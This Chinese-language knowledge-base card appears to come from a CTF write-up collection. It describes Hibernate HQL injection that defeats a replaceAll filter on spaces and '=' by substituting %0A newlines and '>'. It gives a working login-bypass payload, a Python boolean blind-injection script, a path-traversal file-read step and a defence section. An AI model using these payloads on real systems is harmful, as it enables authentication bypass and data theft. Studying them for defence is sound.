---
id: web-generic-sqli-hql-newline-gt-bypass-replaceall-filter
title: Hibernate HQL 拼接注入绕过 replaceAll 过滤：换行 %0A 顶替空格、用大于号顶替被删的等号，完成登录绕过与布尔盲注
type: scenario
domain: web
path: web/generic/sqli
technique: hql-newline-gt-bypass-replaceall-filter
tags:
- sqli
- hibernate
- hql
- filter-bypass
- newline
- blind-sqli
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1456
  verified_at: '2026-12-21T05:19:39+08:00'
  notes: 已对照原文对应登录注入题节与图片 30/31 核对：loginCheck 的 replaceAll 空格/等号、username_matcher 未用于拦截、HQL 拼接 from User where name ='..' and password = '..'；登录 payload 与盲注脚本（>20000 判真、chr(j-1)）与原文一致，仅将目标路径匿名为 /login 与 target；无比赛名/题名。
url: /docs/web/generic/sqli/web-generic-sqli-hql-newline-gt-bypass-replaceall-filter/
draft: false
kb_aliases:
- HQL 换行绕过空格过滤
- replaceAll 删除空格与等号
- '%0A 代替空格'
- 大于号代替等号
- HQL 登录绕过
- HQL 布尔盲注 ascii(substr())
---

## 一句话结论

Java 登录把 `user.name` 拼进 HQL `from User where name ='...' and password = '...'`，而 `loginCheck` 只做了 `replaceAll(" ","")` 和 `replaceAll("=","")`，且只为 password 做了正则校验（username 的 `username_matcher` 建了但没用来拦截）。空格和等号被删照样能注入：用 `%0A`（URL 解码后是换行，HQL 词法视作空白）代替空格，用 `>` 代替 `=`，提交 `user.name=admin'%0Aor%0A'1'%3E'0'%0Aor%0Aname%0Alike%0A'admin&user.password=1` 即可登录绕过；同一位置把 `(select ascii(substr(id,i,1)) from Flag where id<2)<'j'` 塞进 name 可做布尔盲注逐字读库里的 flag。

## 原理

- **漏洞点（反编译截图）**：取 `request.getParameter("user.name")` / `("user.password")` 后，对两者做 `replaceAll(" ","")` 与 `replaceAll("=","")`；随后 `username_matcher = Pattern.compile(...).matcher(name)`、`password_matcher = ...matcher(password)`，但 if 里只判断 `password_matcher.find()`，username 的正则匹配结果被丢弃。
- **HQL 拼接**：`"from User where name ='" + name + "' and password = '" + password + "'"`（Struts2/Hibernate），单引号未转义，可直接闭合字符串。
- **绕过滤两板斧**：
  - 空格被删 → 用换行 `%0A`（HQL/JPQL 词法把换行当空白）分隔关键字；
  - `=` 被删 → 用比较/匹配运算符 `>`、`<`、`like` 替代。
- **登录绕过**：`user.name` 解码后为 `admin' or '1'>'0' or name like 'admin`（末尾不闭合，接原句剩下的 `' and password = '...'`），整体变成 `... where name ='admin' or '1'>'0' or name like 'admin' and password = '1'`，永真且 `like 'admin'` 限定回 admin 用户。
- **布尔盲注**：把条件做成 `(select ascii(substr(id,{i},1)) from Flag where id<2)<'{j}'` 拼在 `or` 后；`ascii(substr(...)) < j` 为真时页面长度不同（原文 `len(r.text) > 20000` 判定），因比较是 `<`，命中的上一字符 `chr(j-1)` 即真实字符。
- **前置**：`/loadimage?fileName=../../WEB-INF/web.xml` 读配置拿到 struts.xml → 读 `WEB-INF/classes/.../*.class` 反编译得到 loginCheck 源码与路径。

## 触发条件

- Java + Hibernate（HQL）/Struts2 应用，登录查询由字符串拼接构造 HQL；
- 过滤仅删除空格与 `=`（未处理引号、未参数化）；
- 存在可用作布尔 oracle 的回显（登录成功/失败响应长度或内容不同）；
- 用户名参数走 HQL，password 受正则限制（所以注入全部放 `user.name`）。

## 利用步骤

1. 通过任意文件读（如 `loadimage?fileName=../../WEB-INF/...`）拿 web.xml、struts.xml 与登录 Action 的 class，反编译得到 HQL 拼接方式与过滤代码。
2. 确认过滤规则：空格与 `=` 被删、password 正则生效、username 正则不拦截。
3. 构造登录绕过：`user.name=admin'%0Aor%0A'1'%3E'0'%0Aor%0Aname%0Alike%0A'admin` & `user.password=1`。
4. 构造盲注条件并循环：`(select%0Aascii(substr(id,{i},1))%0Afrom%0AFlag%0Awhere%0Aid<2)<'{j}'`，放在 `admin'%0Aor%0A` 与 `%0Aor%0Aname%0Alike%0A'admin` 之间。
5. 按响应长度（如 >20000）判真假，j 从 1 枚举到 254，命中时记 `chr(j-1)`，i 从 1 递增拼出 flag。

## PoC

```python
import requests
s = requests.session()
flag = ''
for i in range(1, 50):
    for j in range(1, 255):
        cond = ("(select%0Aascii(substr(id," + str(i) + ",1))%0Afrom%0AFlag%0Awhere%0Aid<2)<'" + str(j) + "'")
        url = ("http://target/login?user.name=admin'%0Aor%0A" + cond +
               "%0Aor%0Aname%0Alike%0A'admin&user.password=1")
        r = s.get(url)
        if len(r.text) > 20000:      # 条件为真时页面长度不同
            flag += chr(j - 1)       # ascii < j 为真 -> 真字符是 j-1
            print(i, flag)
            break
print(flag)
```

登录绕过（单发）：

```text
/login?user.name=admin%27%0Aor%0A%271%27%3E%270'%0Aor%0Aname%0Alike%0A'admin&user.password=1
# user.name 解码: admin' or '1'>'0' or name like 'admin
# 拼入 HQL: ... where name ='admin' or '1'>'0' or name like 'admin' and password = '1'
```

## 变体与关联

- 关联（HQL 注入基础与各类 HQL 绕过）：[[web-generic-sqli-hibernate-hql-native-query-injection]]、[[web-generic-sqli-hibernate-hql-backslash-escape-union]]、[[web-generic-sqli-hibernate-hql-function-keyword-escape]]、[[web-generic-sqli-hibernate-hql-sql-function-escape]]、[[web-generic-sqli-hql-backslash-quote-doubling-bypass]]、[[web-generic-sqli-hql-nhibernate-antlr-error-mssql-cast-extraction]]、[[web-generic-sqli-mes-hql-append-find-actions]]、[[cookieshop-custorder-search-jpql-concat-injection]]。
- 关联（同类"黑名单替换被换行/运算符绕过"）：[[web-generic-sqli-versioned-comment-newline-tamper-waf-bypass]] 等 WAF 绕过卡。
- 变体：若 `%0A` 被拦，可换 `%0D%0A`、`%09`（Tab）或 HQL 允许的注释/括号；无 `=` 时也可用 `like`、`in`、`between`、`is null` 构造条件；盲注也可换时间盲注（HQL 里可用 `case when` 配 `sleep` 的数据库方言，但取决于方言支持）。
- 边界：password 侧的正则若也覆盖全部注入字符则需把注入放在未被校验的参数；`user.name` 若带 `.` 需确认 Struts2 参数绑定能落到嵌套属性。

## 检测与防御

- 修复根因：HQL 用参数化查询（`setParameter("name", name)`）而不是字符串拼接；引号也须转义/校验但不应作为主要防线。
- 输入规范化：对用户名等字段按白名单（如 `[A-Za-z0-9_]+`）校验；过滤控制字符（`%0A`、`%0D`、Tab）与 `'`、`>`、`<`、`like` 等 HQL 关键字/符号。
- 日志/检测：登录失败日志中出现换行、`or`、`select`、`ascii(substr` 等特征即告警；SQL/HQL 错误回显统一关闭。
- 补齐代码缺陷：任何 `Matcher` 校验都必须真正放进 if 条件并失败即拒；为 username 也加同等校验。
